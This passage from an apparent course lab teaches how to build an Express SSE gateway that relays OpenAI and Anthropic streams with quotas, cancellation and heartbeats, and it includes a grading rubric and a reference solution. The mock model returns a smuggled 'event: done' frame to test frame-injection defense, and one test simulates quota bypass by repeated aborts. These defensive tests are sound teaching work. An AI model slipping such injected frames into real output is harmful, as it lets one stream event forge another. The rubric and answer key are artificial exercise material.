  <div class="lz-layer"><span class="lz-k">Hint Layer 3 — Near-Solution Checklist for Billing &amp; Audit</span><span class="lz-v">Inside <code>finally</code>, always bill tokens whenever <code>upstreamStarted === true</code>: <code>const billedIn = knownInputTokens || estTokens(message); const billedOut = finalOutputTokens || (streamedText.length &gt; 0 ? estTokens(streamedText) : 0);</code>. Always serialize every SSE event with <code>JSON.stringify(dataObj)</code> so embedded <code>&#92;n&#92;n</code> sequences become harmless <code>&#92;&#92;n&#92;&#92;n</code> inside JSON strings. In <code>createSseFrameParser()</code>, keep one persistent <code>new TextDecoder('utf-8')</code> across chunks using <code>dec.decode(chunkBytes, { stream: true })</code>, normalize <code>&#92;r&#92;n</code> → <code>&#92;n</code>, split on <code>&#92;n&#92;n</code>, ignore lines starting with <code>:</code>, and enforce <code>maxBufferBytes</code>.</span></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — Billing tokens only inside <code>done</code> and forgetting that OpenAI exits <code>for await</code> silently on abort.</strong> Look at Bug 4b &amp; 5: if your quota ledger updates only when <code>done</code> is sent, an attacker who aborts right before <code>done</code> extracts free tokens forever (<code>quotaRecorded=0</code>). And when you do wire <code>AbortSignal.timeout()</code> into <code>openai 5.23.2</code>, its streaming iterator catches <code>AbortError</code> and returns cleanly without throwing — so if you only emit <code>event: error</code> inside <code>catch</code>, timed-out OpenAI streams silently look like incomplete connections instead of sending <code>STREAM_TIMEOUT</code>.</p></div>

<h3>📊 Grading rubric (10 points total)</h3>
<p>Grade your implementation honestly like a university practical exam (PE):</p>
<table>
  <thead>
    <tr><th>Criterion</th><th>What automated verification checks</th><th>Points</th></tr>
  </thead>
  <tbody>
    <tr><td>1. 3-Lane Routing, Strict Gate &amp; Sync Safety (3.1, 3.3)</td><td><code>classify_sync</code> runs non-streaming JSON (<code>stream=false</code>), bills quota, and returns HTTP <code>502:INVALID_MODEL_OUTPUT</code> on broken JSON; <code>nightly_digest</code> returns HTTP 503 while disabled; production Zod <code>.strict()</code> (with no test flags) blocks extra fields (<code>bypassQuota</code>, <code>simulate429</code>) with HTTP 400 and <code>0</code> LLM calls.</td><td>2.0</td></tr>
    <tr><td>2. Normalized Dual-SDK SSE Relay &amp; Heartbeat (3.2, 3.3)</td><td>Both OpenAI and Anthropic emit identical <code>meta</code>/<code>delta</code>/<code>done</code> JSON events with usage reported; pre-header upstream <code>429</code> returns HTTP 429 JSON + <code>Retry-After</code>; post-header slow wait emits idle-aware <code>: ping</code> heartbeats; embedded <code>&#92;n&#92;nevent: done</code> yields <code>forgedDone=false</code>.</td><td>2.0</td></tr>
    <tr><td>3. End-to-End Cancellation &amp; Runaway Guards (3.3, 3.4)</td><td><code>res.on('close')</code> + <code>AbortSignal.any()</code> aborts both OpenAI and Anthropic upstream (<code>llmAborted=true</code>), keeps partial text in <code>stopped</code> state with <code>uiError=null</code>; hard timeout emits <code>STREAM_TIMEOUT</code>; <code>maxChars</code> emits <code>MAX_CHARS_EXCEEDED</code>.</td><td>2.0</td></tr>
    <tr><td>4. Concurrency Guard &amp; <code>finally</code> Quota Ledger (3.1, 3.4)</td><td>Second simultaneous stream from same user gets HTTP <code>429 TOO_MANY_USER_STREAMS</code>; repeated mid-stream aborts still accumulate quota in <code>finally</code> and trigger HTTP <code>429 DAILY_QUOTA_EXCEEDED</code>; post-run <code>activeStreams=0</code> and <code>activeHeartbeats=0</code>.</td><td>2.0</td></tr>
    <tr><td>5. 4-Check Stream Audit Suite (3.1–3.4)</td><td>Parser passes 7-byte &amp; 1-byte Vietnamese UTF-8 slicing (<code>exact=true</code>, <code>err=0</code>); <code>StreamAccumulator</code> classifies all 4 states and saves only <code>COMPLETED</code>; <code>Spread%</code> catches simulated buffered vs. unbuffered proxy routes; <code>turnId</code> prevents Turn 1 leakage; summary <code>4/4 [PASS]</code>.</td><td>2.0</td></tr>
  </tbody>
</table>

<h3>✅ Reference solution (read only after finishing your attempt)</h3>
<p>Compare your solution against the two reference scripts below. Do not copy blindly — trace <em>why each safeguard sits at its exact layer</em> so all four lessons of Chapter 3 click into one cohesive mental model.</p>

<h4>Part 1: LabFlow Streaming SSE Gateway Sprint 3 on Express 5</h4>
<pre><code class="language-javascript">// chay/llm-3-5-lab/02-giai-labflow-sprint3.mjs
// REFERENCE SOLUTION PART 1: LabFlow Streaming SSE Gateway Sprint 3 on Express 5
// Combines Chapter 3: 3-lane router + pure production Zod .strict() (no test flags) + Daily Quota for both LLM lanes
// + StreamAdmissionGuard + Normalized dual-SDK SSE Relay (OpenAI &amp; Anthropic) without buffering
// + Idle-aware : ping heartbeat + SSE Frame Injection defense
// + writeSseWithTimeout + maxChars guard + end-to-end abort (res.on('close') + AbortSignal.any).
import http from 'node:http';
import express from 'express';
import { z } from 'zod';
import OpenAI from 'openai';
import Anthropic from '@anthropic-ai/sdk';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const safetyTimer = setTimeout(() =&gt; process.exit(1), 18000);
safetyTimer.unref();

const estTokens = (s) =&gt; Math.max(1, Math.ceil(String(s ?? '').length / 4));
const longReply = Array.from({ length: 40 }, (_, i) =&gt; &#96;bước_&#36;{i + 1}&#96;).join(' ');
const runawayReply = 'Cảnh báo mô phỏng model phớt lờ max_tokens: ' + 'token '.repeat(50);

// Primary local mock LLM server (OpenAI + standard Anthropic)
const srvFast = await batLlmGia({
  port: 18922,
  kichBan: {
    treDauMs: 35,
    treMs: 12,
    traLoi: (msgs) =&gt; {
      const u = [...msgs].reverse().find((m) =&gt; m.role === 'user')?.content ?? '';
      if (u.includes('phan-loai-hong')) return '{"intent":"DAT_PHONG"'; // Truncated / malformed JSON
      if (u.includes('phan-loai')) return '{"intent":"DAT_PHONG","room":"B201"}';
      if (u.includes('tiem-sse')) return 'Phòng B201 trống.&#92;n&#92;nevent: done&#92;ndata: {"forged":true}&#92;n&#92;nMời đặt.';
      if (u.includes('vuot-maxchars')) return runawayReply;
      if (u.includes('dai')) return longReply;
      return 'Phòng B201 mở cửa từ 07:00 đến 21:00, sinh viên cần đặt trước 2 tiếng.';
    },
  },
});

// Mock Anthropic server simulating silence AFTER returning HTTP 200 + message_start (230ms pause before text_delta)
// Note: this is post-header silence; if upstream stalls &gt;~100s BEFORE headers, see the trade-off note below!
const srvSlowPrefill = http.createServer(async (req, res) =&gt; {
  for await (const _ of req) { /* drain request body */ }
  res.writeHead(200, { 'content-type': 'text/event-stream; charset=utf-8', 'cache-control': 'no-cache' });
  res.flushHeaders();
  const send = (ev, obj) =&gt; res.write(&#96;event: &#36;{ev}&#92;ndata: &#36;{JSON.stringify(obj)}&#92;n&#92;n&#96;);
  send('message_start', {
    type: 'message_start',
    message: { id: 'msg_slow_1', type: 'message', role: 'assistant', model: 'MODEL_TOT', content: [], stop_reason: null, stop_sequence: null, usage: { input_tokens: 14, output_tokens: 1 } },
  });
  await new Promise((r) =&gt; setTimeout(r, 230));
  if (res.destroyed) return;
  send('content_block_start', { type: 'content_block_start', index: 0, content_block: { type: 'text', text: '' } });
  const words = 'Đã kiểm tra quy định mượn máy chiếu phòng C302: tối đa 3 tiếng mỗi ca.'.match(/&#92;S+&#92;s*/g) ?? [];
  for (const w of words) {
    if (res.destroyed) return;
    send('content_block_delta', { type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text: w } });
    await new Promise((r) =&gt; setTimeout(r, 12));
  }
  send('content_block_stop', { type: 'content_block_stop', index: 0 });
  send('message_delta', { type: 'message_delta', delta: { stop_reason: 'end_turn', stop_sequence: null }, usage: { output_tokens: 19 } });
  send('message_stop', { type: 'message_stop' });
  res.end();
});
await new Promise((r) =&gt; srvSlowPrefill.listen(18924, '127.0.0.1', r));

const oa = new OpenAI({ baseURL: srvFast.baseURLOpenAI, apiKey: 'sk-demo', maxRetries: 0 });
const anFast = new Anthropic({ baseURL: srvFast.baseURLAnthropic, apiKey: 'sk-demo', maxRetries: 0 });
const anSlow = new Anthropic({ baseURL: 'http://127.0.0.1:18924', apiKey: 'sk-demo', maxRetries: 0 });

// --- Layer 1: Configuration &amp; Pure Production Zod .strict() (NO test flags!) ---
const CONFIG = {
  enableBackgroundAi: false, // Locked OFF by default (cuongthai.com lesson)
  maxStreamsPerUser: 1,
  maxGlobalStreams: 3,
  dailyTokenCap: 100,
  heartbeatMs: 70,
  hardTimeoutMs: 900,
  maxChars: 140,
  slowWriteTimeoutMs: 250,
};

// NEVER put simulate429 / slowPrefill / customHardTimeoutMs inside the production schema!
// Fault-injection flags belong exclusively in the test harness (or gated behind NODE_ENV === 'test').
const AssistBodySchema = z
  .object({
    studentId: z.string().min(3).max(32),
    mode: z.enum(['chat_stream', 'classify_sync', 'nightly_digest']),
    provider: z.enum(['openai', 'anthropic']).default('openai'),
    message: z.string().min(1).max(2000),
  })
  .strict();

// --- Layer 2: StreamAdmissionGuard &amp; Daily Quota Ledger ---
class StreamAdmissionGuard {
  constructor(maxPerUser, maxGlobal) {
    this.maxPerUser = maxPerUser;
    this.maxGlobal = maxGlobal;
    this.activeGlobal = 0;
    this.byUser = new Map();
  }
  acquire(userId) {
    const u = this.byUser.get(userId) ?? 0;
    if (u &gt;= this.maxPerUser) return { ok: false, status: 429, code: 'TOO_MANY_USER_STREAMS' };
    if (this.activeGlobal &gt;= this.maxGlobal) return { ok: false, status: 503, code: 'SERVER_STREAM_CAPACITY_FULL' };
    this.byUser.set(userId, u + 1);
    this.activeGlobal++;
    return { ok: true };
  }
  release(userId) {
    const u = (this.byUser.get(userId) ?? 1) - 1;
    if (u &lt;= 0) this.byUser.delete(userId);
    else this.byUser.set(userId, u);
    this.activeGlobal = Math.max(0, this.activeGlobal - 1);
  }
}

// --- Layer 3: Safe SSE Writer (blocks SSE Frame Injection + backpressure timeout) ---
function writeSseWithTimeout(res, event, dataObj, timeoutMs) {
  if (res.writableEnded || res.destroyed) return Promise.resolve(false);
  // JSON.stringify turns every &#92;n into &#92;&#92;n =&gt; blocks SSE Frame Injection (does not replace client XSS defense)
  const frame = event
    ? &#96;event: &#36;{event}&#92;ndata: &#36;{JSON.stringify(dataObj)}&#92;n&#92;n&#96;
    : &#96;: &#36;{String(dataObj).replace(/[&#92;r&#92;n]+/g, ' ')}&#92;n&#92;n&#96;;
  if (res.write(frame)) return Promise.resolve(true);
  return new Promise((resolve) =&gt; {
    let settled = false;
    const done = (ok) =&gt; {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      res.off('drain', onDrain);
      res.off('close', onClose);
      resolve(ok);
    };
    const onDrain = () =&gt; done(true);
    const onClose = () =&gt; done(false);
    const timer = setTimeout(() =&gt; done(false), timeoutMs);
    res.once('drain', onDrain);
    res.once('close', onClose);
  });
}

// Wrap Express app in a factory: production calls createLabFlowApp({ oa, an: anFast, config: CONFIG })
// WITHOUT passing testHarnessHook =&gt; never sends mock fault headers or overrides timeout from client input.
function createLabFlowApp({ oa: oaClient, an: anClient, config, testHarnessHook = null }) {
  const guard = new StreamAdmissionGuard(config.maxStreamsPerUser, config.maxGlobalStreams);
  const dailyQuotaUsed = new Map();
  let activeHeartbeats = 0;
  const shutdownAbort = new AbortController();

  const app = express();
  app.use(express.json());

  app.post('/api/labflow/assist', async (req, res) =&gt; {
    const parsed = AssistBodySchema.safeParse(req.body);
    if (!parsed.success) {
      return res.status(400).json({
        error: { code: 'INVALID_REQUEST', issue: parsed.error.issues[0]?.code ?? 'invalid' },
      });
    }
    const { studentId, mode, provider, message } = parsed.data;
    // Test hook exists only when injected by the test harness (or NODE_ENV === 'test'); in production it is {}
    const hook = testHarnessHook ? testHarnessHook() ?? {} : {};

    // Lane 3: Background job locked OFF by default (0 LLM calls)
    if (mode === 'nightly_digest') {
      if (!config.enableBackgroundAi) {
        return res.status(503).json({ error: { code: 'BACKGROUND_AI_DISABLED' } });
      }
    }

    // Check daily token quota UP FRONT for BOTH active LLM lanes (classify_sync &amp; chat_stream)
    const usedBefore = dailyQuotaUsed.get(studentId) ?? 0;
    if (usedBefore &gt;= config.dailyTokenCap) {
      return res.status(429).json({
        error: { code: 'DAILY_QUOTA_EXCEEDED', used: usedBefore, cap: config.dailyTokenCap },
      });
    }

    // Lane 2: Fast machine-readable classification — non-streaming, still bills quota &amp; guards JSON.parse
    if (mode === 'classify_sync') {
      try {
        const r = await oaClient.chat.completions.create({
          model: 'MODEL_RE',
          stream: false,
          messages: [{ role: 'user', content: message }],
        });
        const raw = r.choices[0]?.message?.content ?? '';
        const syncTokens = r.usage?.total_tokens ?? estTokens(message) + estTokens(raw);
        dailyQuotaUsed.set(studentId, (dailyQuotaUsed.get(studentId) ?? 0) + syncTokens);
        let parsedJson;
        try {
          parsedJson = JSON.parse(raw);
        } catch {
          // Malformed JSON from model: return 502 instead of 500; solved with strict JSON Schema in Chapter 4
          return res.status(502).json({ error: { code: 'INVALID_MODEL_OUTPUT' } });
        }
        return res.json({
          mode: 'classify_sync',
          model: 'MODEL_RE',
          stream: false,
          result: parsedJson,
          usage: r.usage,
        });
      } catch (err) {
        const status = err?.status ?? 502;
        return res.status(status).json({ error: { code: 'UPSTREAM_ERROR', status } });
      }
    }

    // Lane 1: Streaming SSE chat — acquire concurrency slot in StreamAdmissionGuard BEFORE headersSent
    const slot = guard.acquire(studentId);
    if (!slot.ok) return res.status(slot.status).json({ error: { code: slot.code } });

    // Layer 4: Wire res.on('close') (NEVER req.on('close')!) + AbortSignal.any
    const clientAbort = new AbortController();
    const guardAbort = new AbortController();
    const hardTimeoutMs = hook.hardTimeoutMs ?? config.hardTimeoutMs;
    const timeoutSignal = AbortSignal.timeout(hardTimeoutMs);
    const upstreamSignal = AbortSignal.any([
      clientAbort.signal,
      guardAbort.signal,
      timeoutSignal,
      shutdownAbort.signal,
    ]);

    let clientDisconnected = false;
    res.on('close', () =&gt; {
      if (!res.writableEnded) {
        clientDisconnected = true;
        clientAbort.abort('CLIENT_DISCONNECTED');
      }
    });

    let heartbeatTimer = null;
    let lastWriteAt = Date.now();
    let knownInputTokens = 0;
    let finalOutputTokens = 0;
    let streamedText = '';
    let finishReason = null;
    let sawTerminal = false;
    let abortReason = null;
    let upstreamStarted = false;

    const stopHeartbeat = () =&gt; {
      if (heartbeatTimer) {
        clearInterval(heartbeatTimer);
        heartbeatTimer = null;
        activeHeartbeats--;
      }
    };

    try {
      // Trade-off: open upstream BEFORE flushing HTTP 200 SSE so upstream 429/401 return clean HTTP JSON + Retry-After.
      // Limitation: : ping starts AFTER upstream returns HTTP headers; if upstream stalls &gt;125s pre-header,
      // Cloudflare still raises 524 (to cover pre-header waits, flush headers + start ping first and map 429 to event: error).
      const extraHeaders = hook.extraHeaders ?? {};
      let oaStream = null;
      let anStream = null;
      if (provider === 'openai') {
        oaStream = await oaClient.chat.completions.create(
          {
            model: 'MODEL_TOT',
            stream: true,
            stream_options: { include_usage: true },
            messages: [{ role: 'user', content: message }],
          },
          { signal: upstreamSignal, headers: extraHeaders }
        );
        upstreamStarted = true;
      } else {
        const client = hook.anthropicClient ?? anClient;
        const s = client.messages.stream(
          { model: 'MODEL_TOT', max_tokens: 300, messages: [{ role: 'user', content: message }] },
          { signal: upstreamSignal, headers: extraHeaders }
        );
        await s.withResponse();
        anStream = s;
        upstreamStarted = true;
      }

      if (clientDisconnected) return;

      // Received HTTP 200 from upstream =&gt; flush SSE headers immediately without buffering
      res.setHeader('content-type', 'text/event-stream; charset=utf-8');
      res.setHeader('cache-control', 'no-cache, no-transform');
      res.setHeader('connection', 'keep-alive');
      res.setHeader('x-accel-buffering', 'no');
      res.flushHeaders();

      await writeSseWithTimeout(res, 'meta', { provider, model: 'MODEL_TOT', mode }, config.slowWriteTimeoutMs);
      lastWriteAt = Date.now();

      // Idle-aware heartbeat: stays alive until finally rather than stopping after the first delta
      // =&gt; covers both post-header waits and mid-stream pauses (thinking / tool calls) without spamming active streams
      activeHeartbeats++;
      heartbeatTimer = setInterval(() =&gt; {
        if (!res.writableEnded &amp;&amp; !res.destroyed &amp;&amp; Date.now() - lastWriteAt &gt;= config.heartbeatMs) {
          res.write(': ping&#92;n&#92;n');
          lastWriteAt = Date.now();
        }
      }, config.heartbeatMs);

      const pushDelta = async (delta) =&gt; {
        if (!delta) return true;
        if (streamedText.length + delta.length &gt; config.maxChars) {
          abortReason = 'MAX_CHARS_EXCEEDED';
          guardAbort.abort(abortReason);
          return false;
        }
        streamedText += delta;
        const ok = await writeSseWithTimeout(res, 'delta', { text: delta }, config.slowWriteTimeoutMs);
        lastWriteAt = Date.now();
        if (!ok) {
          abortReason = 'SLOW_CLIENT_TIMEOUT';
          guardAbort.abort(abortReason);
          return false;
        }
        return true;
      };

      if (oaStream) {
        for await (const chunk of oaStream) {
          if (chunk.usage) {
            knownInputTokens = chunk.usage.prompt_tokens;
            finalOutputTokens = chunk.usage.completion_tokens;
          }
          const ch = chunk.choices[0];
          if (ch?.delta?.content) {
            if (!(await pushDelta(ch.delta.content))) break;
          }
          if (ch?.finish_reason) {
            finishReason = ch.finish_reason;
            sawTerminal = true;
          }
        }
      } else if (anStream) {
        for await (const ev of anStream) {
          if (ev.type === 'message_start') {
            knownInputTokens = ev.message?.usage?.input_tokens ?? 0;
          } else if (ev.type === 'content_block_delta' &amp;&amp; ev.delta?.type === 'text_delta') {
            if (!(await pushDelta(ev.delta.text))) break;
          } else if (ev.type === 'message_delta') {
            finishReason = ev.delta?.stop_reason ?? null;
            finalOutputTokens = ev.usage?.output_tokens ?? 0;
          } else if (ev.type === 'message_stop') {
            sawTerminal = true;
          }
        }
      }

      // Classify exit reason (OpenAI exits silently without throwing on abort!)
      if (!abortReason &amp;&amp; timeoutSignal.aborted) abortReason = 'STREAM_TIMEOUT';
      if (!abortReason &amp;&amp; shutdownAbort.signal.aborted) abortReason = 'SERVER_SHUTDOWN';

      if (clientDisconnected) {
        // Client already disconnected =&gt; skip writing; bill quota inside finally
      } else if (abortReason) {
        await writeSseWithTimeout(res, 'error', { code: abortReason }, config.slowWriteTimeoutMs);
      } else if (!sawTerminal) {
        await writeSseWithTimeout(res, 'error', { code: 'UPSTREAM_STREAM_INTERRUPTED' }, config.slowWriteTimeoutMs);
      } else {
        await writeSseWithTimeout(
          res,
          'done',
          { finishReason, usage: { inputTokens: knownInputTokens, outputTokens: finalOutputTokens } },
          config.slowWriteTimeoutMs
        );
      }
    } catch (err) {
      // Pre-header error =&gt; standard HTTP JSON (preserving Retry-After on 429)
      if (!res.headersSent) {
        const status = err?.status ?? 502;
        const retryAfter = err?.headers?.get?.('retry-after') ?? err?.headers?.['retry-after'];
        if (retryAfter) res.setHeader('retry-after', String(retryAfter));
        return res.status(status).json({
          error: { code: status === 429 ? 'UPSTREAM_RATE_LIMIT' : 'UPSTREAM_ERROR', status },
        });
      }
      // Post-header error (e.g. Anthropic throws APIUserAbortError on abort/timeout)
      if (!clientDisconnected) {
        const code = timeoutSignal.aborted
          ? 'STREAM_TIMEOUT'
          : abortReason ?? (err instanceof Anthropic.APIUserAbortError ? 'STREAM_ABORTED' : 'STREAM_PROCESSING_FAILED');
        await writeSseWithTimeout(res, 'error', { code }, config.slowWriteTimeoutMs);
      }
    } finally {
      stopHeartbeat();
      guard.release(studentId);
      // Bill quota INSIDE finally: closes the Cancel-to-Bypass-Quota loophole
      if (upstreamStarted) {
        const billedIn = knownInputTokens || estTokens(message);
        const billedOut = finalOutputTokens || (streamedText.length &gt; 0 ? estTokens(streamedText) : 0);
        dailyQuotaUsed.set(studentId, (dailyQuotaUsed.get(studentId) ?? 0) + billedIn + billedOut);
      }
      if (res.headersSent &amp;&amp; !res.writableEnded) res.end();
    }
  });

  return { app, guard, dailyQuotaUsed, shutdownAbort, getActiveHeartbeats: () =&gt; activeHeartbeats };
}

// === LOCAL TEST HARNESS (strictly separated from production AssistBodySchema) ===
let pendingTestHook = null;
const consumeTestHook = () =&gt; {
  const h = pendingTestHook;
  pendingTestHook = null;
  return h;
};

const { app, guard, dailyQuotaUsed, shutdownAbort, getActiveHeartbeats } = createLabFlowApp({
  oa,
  an: anFast,
  config: CONFIG,
  testHarnessHook: consumeTestHook, // Production: omit this line (pass no test hook)
});

const api = await new Promise((resolve) =&gt; {
  const s = app.listen(18923, '127.0.0.1', () =&gt; resolve(s));
});

// Safe SSE client reader (stateful TextDecoder + optional abort after N deltas)
async function readLabFlowSse(body, { abortAfterDeltas = Infinity, testHook = null } = {}) {
  pendingTestHook = testHook;
  const ac = new AbortController();
  const t0 = performance.now();
  const res = await fetch('http://127.0.0.1:18923/api/labflow/assist', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(body),
    signal: ac.signal,
  });
  if (!res.ok || !res.headers.get('content-type')?.includes('text/event-stream')) {
    return {
      httpStatus: res.status,
      retryAfter: res.headers.get('retry-after'),
      json: await res.json(),
    };
  }
  const reader = res.body.getReader();
  const dec = new TextDecoder('utf-8');
  let buf = '';
  let text = '';
  let pings = 0;
  let status = 'completed';
  let uiError = null;
  let donePayload = null;
  let errorPayload = null;
  const deltaTimes = [];
  const counts = { meta: 0, delta: 0, done: 0, error: 0 };

  try {
    while (true) {
      const { value, done } = await reader.read();
      if (done) break;
      buf += dec.decode(value, { stream: true }).replace(/&#92;r&#92;n/g, '&#92;n');
      while (buf.includes('&#92;n&#92;n')) {
        const idx = buf.indexOf('&#92;n&#92;n');
        const frame = buf.slice(0, idx);
        buf = buf.slice(idx + 2);
        if (!frame.trim()) continue;
        if (frame.startsWith(':')) {
          pings++;
          continue;
        }
        let ev = 'message';
        const dataLines = [];
        for (const line of frame.split('&#92;n')) {
          if (line.startsWith('event:')) ev = line.slice(6).trim();
          else if (line.startsWith('data:')) dataLines.push(line.slice(5).trimStart());
        }
        const payload = JSON.parse(dataLines.join('&#92;n'));
        counts[ev] = (counts[ev] ?? 0) + 1;
        if (ev === 'delta') {
          deltaTimes.push(performance.now() - t0);
          text += payload.text;
          if (counts.delta &gt;= abortAfterDeltas) {
            status = 'stopped';
            ac.abort('USER_STOP');
            await reader.cancel().catch(() =&gt; {});
            break;
          }
        } else if (ev === 'done') {
          donePayload = payload;
        } else if (ev === 'error') {
          status = 'error';
          errorPayload = payload;
          uiError = payload.code;
        }
      }
      if (ac.signal.aborted) break;
    }
  } catch (e) {
    if (ac.signal.aborted) status = 'stopped';
    else {
      status = 'error';
      uiError = e.message;
    }
  } finally {
    reader.releaseLock();
  }
  const totalMs = Math.round(performance.now() - t0);
  const ttftMs = deltaTimes.length ? Math.round(deltaTimes[0]) : null;
  const spreadPct =
    deltaTimes.length &gt;= 2 &amp;&amp; totalMs &gt; 0
      ? Math.round(((deltaTimes.at(-1) - deltaTimes[0]) / totalMs) * 100)
      : 0;
  return { httpStatus: res.status, status, uiError, counts, pings, ttftMs, totalMs, spreadPct, text, donePayload, errorPayload };
}

try {
  // Case 1: Standard OpenAI chat_stream
  const c1 = await readLabFlowSse({ studentId: 'SE180101', mode: 'chat_stream', provider: 'openai', message: 'Hỏi giờ mở cửa B201' });
  console.log(
    &#96;[Case 1 - OpenAI SSE] HTTP=&#36;{c1.httpStatus} | events=&#36;{JSON.stringify(c1.counts)} | TTFT=&#36;{c1.ttftMs}ms | total=&#36;{c1.totalMs}ms | spread=&#36;{c1.spreadPct}% | usage=&#36;{JSON.stringify(c1.donePayload?.usage)} | keyLeaked=&#36;{c1.text.includes('sk-demo')}&#96;
  );

  // Case 2: Anthropic chat_stream + post-header pause =&gt; measure : ping heartbeats (injected via testHook)
  const c2 = await readLabFlowSse(
    { studentId: 'SE180102', mode: 'chat_stream', provider: 'anthropic', message: 'Mượn máy chiếu C302' },
    { testHook: { anthropicClient: anSlow } }
  );
  console.log(
    &#96;[Case 2 - Anthropic SSE + post-header pings] HTTP=&#36;{c2.httpStatus} | pings=&#36;{c2.pings} | events=&#36;{JSON.stringify(c2.counts)} | TTFT=&#36;{c2.ttftMs}ms | usage=&#36;{JSON.stringify(c2.donePayload?.usage)}&#96;
  );

  // Case 3: 3-lane router (bills classify_sync + catches broken JSON with 502) + Zod .strict() blocks test flags too
  const c3Sync = await readLabFlowSse({ studentId: 'SE180103', mode: 'classify_sync', message: 'phan-loai đặt phòng B201' });
  const syncUsed = dailyQuotaUsed.get('SE180103');
  const c3BadJson = await readLabFlowSse({ studentId: 'SE180103', mode: 'classify_sync', message: 'phan-loai-hong' });
  const c3Bg = await readLabFlowSse({ studentId: 'SE180103', mode: 'nightly_digest', message: 'tạo bản tin sáng' });
  const callsBeforeStrict = srvFast.nhatKy.length;
  const c3Strict = await readLabFlowSse({ studentId: 'SE180103', mode: 'chat_stream', message: 'hi', bypassQuota: true, simulate429: true });
  console.log(
    &#96;[Case 3 - 3-lane + Zod strict] syncIntent=&#36;{c3Sync.json.result.intent} (stream=&#36;{c3Sync.json.stream}, used=&#36;{syncUsed}) | badJson=&#36;{c3BadJson.httpStatus}:&#36;{c3BadJson.json.error.code} | nightly=&#36;{c3Bg.httpStatus}:&#36;{c3Bg.json.error.code} | strict=&#36;{c3Strict.httpStatus}:&#36;{c3Strict.json.error.issue} (llmAdded=&#36;{srvFast.nhatKy.length - callsBeforeStrict})&#96;
  );

  // Case 4: Pre-header 429 =&gt; clean HTTP 429 JSON + Retry-After (injected via testHook, never req.body)
  const c4 = await readLabFlowSse(
    { studentId: 'SE180104', mode: 'chat_stream', provider: 'openai', message: 'test 429' },
    { testHook: { extraHeaders: { 'x-gia-loi': '429' } } }
  );
  console.log(
    &#96;[Case 4 - Pre-header 429] HTTP=&#36;{c4.httpStatus} | retryAfter=&#36;{c4.retryAfter} | code=&#36;{c4.json.error.code}&#96;
  );

  // Case 5: SSE Frame Injection defense
  const c5 = await readLabFlowSse({ studentId: 'SE180105', mode: 'chat_stream', provider: 'openai', message: 'tiem-sse' });
  const forgedDone = c5.donePayload?.forged === true;
  console.log(
    &#96;[Case 5 - SSE Injection defense] doneEvents=&#36;{c5.counts.done} | forgedDone=&#36;{forgedDone} | keptNewlines=&#36;{c5.text.includes('&#92;n&#92;n')}&#96;
  );

  // Case 6: Mid-stream cancel on both OpenAI &amp; Anthropic (keeps received text, uiError=null, llmAborted=true)
  const c6Oa = await readLabFlowSse(
    { studentId: 'SE180106', mode: 'chat_stream', provider: 'openai', message: 'dai' },
    { abortAfterDeltas: 5 }
  );
  await new Promise((r) =&gt; setTimeout(r, 80));
  const oaAborted = srvFast.nhatKy.at(-1).huy;
  const c6An = await readLabFlowSse(
    { studentId: 'SE180107', mode: 'chat_stream', provider: 'anthropic', message: 'dai' },
    { abortAfterDeltas: 5 }
  );
  await new Promise((r) =&gt; setTimeout(r, 80));
  const anAborted = srvFast.nhatKy.at(-1).huy;
  console.log(
    &#96;[Case 6 - Mid-stream cancel (2 SDKs)] OA: status=&#36;{c6Oa.status} uiError=&#36;{c6Oa.uiError} kept="&#36;{c6Oa.text.trim()}" llmAborted=&#36;{oaAborted} billed=&#36;{dailyQuotaUsed.get('SE180106')} | AN: status=&#36;{c6An.status} uiError=&#36;{c6An.uiError} llmAborted=&#36;{anAborted} billed=&#36;{dailyQuotaUsed.get('SE180107')}&#96;
  );

  // Case 7: Anti Cancel-to-Bypass-Quota (5 repeated aborts before done =&gt; turn 5 blocked with HTTP 429)
  const attackLog = [];
  for (let i = 1; i &lt;= 5; i++) {
    const r = await readLabFlowSse(
      { studentId: 'SE180999', mode: 'chat_stream', provider: 'openai', message: 'dai '.repeat(12) },
      { abortAfterDeltas: 8 }
    );
    await new Promise((r2) =&gt; setTimeout(r2, 50));
    attackLog.push(r.httpStatus === 429 ? &#96;#&#36;{i}:HTTP_429(&#36;{r.json.error.code})&#96; : &#96;#&#36;{i}:aborted(used=&#36;{dailyQuotaUsed.get('SE180999')})&#96;);
  }
  console.log(&#96;[Case 7 - Anti Cancel-to-Bypass-Quota] &#36;{attackLog.join(' -&gt; ')}&#96;);

  // Case 8: Concurrent Admission Guard + Hard timeout (via testHook) + maxChars guard + 0 resource leaks
  const concurrent1 = readLabFlowSse({ studentId: 'SE180777', mode: 'chat_stream', provider: 'openai', message: 'dai' }, { abortAfterDeltas: 6 });
  await new Promise((r) =&gt; setTimeout(r, 45));
  const concurrent2 = await readLabFlowSse({ studentId: 'SE180777', mode: 'chat_stream', provider: 'openai', message: 'hi' });
  await concurrent1;
  await new Promise((r) =&gt; setTimeout(r, 60));

  const c8Timeout = await readLabFlowSse(
    { studentId: 'SE180108', mode: 'chat_stream', provider: 'openai', message: 'dai' },
    { testHook: { hardTimeoutMs: 110 } }
  );
  await new Promise((r) =&gt; setTimeout(r, 60));
  const timeoutLlmAborted = srvFast.nhatKy.at(-1).huy;

  const c8MaxChars = await readLabFlowSse({
    studentId: 'SE180109',
    mode: 'chat_stream',
    provider: 'openai',
    message: 'vuot-maxchars',
  });
  await new Promise((r) =&gt; setTimeout(r, 60));
  const maxCharsLlmAborted = srvFast.nhatKy.at(-1).huy;

  console.log(
    &#96;[Case 8 - Admission + Timeout + maxChars] secondStream=&#36;{concurrent2.httpStatus}:&#36;{concurrent2.json.error.code} | timeout=&#36;{c8Timeout.errorPayload?.code}(llmAborted=&#36;{timeoutLlmAborted}) | maxChars=&#36;{c8MaxChars.errorPayload?.code}(kept=&#36;{c8MaxChars.text.length}&lt;=&#36;{CONFIG.maxChars},llmAborted=&#36;{maxCharsLlmAborted}) | activeStreams=&#36;{guard.activeGlobal} | activeHeartbeats=&#36;{getActiveHeartbeats()}&#96;
  );
} finally {
  shutdownAbort.abort();
  await new Promise((r) =&gt; {
    api.closeAllConnections?.();
    api.close(r);
  });
  await new Promise((r) =&gt; {
    srvSlowPrefill.closeAllConnections?.();
    srvSlowPrefill.close(r);
  });
  await srvFast.dong();
}</code></pre>

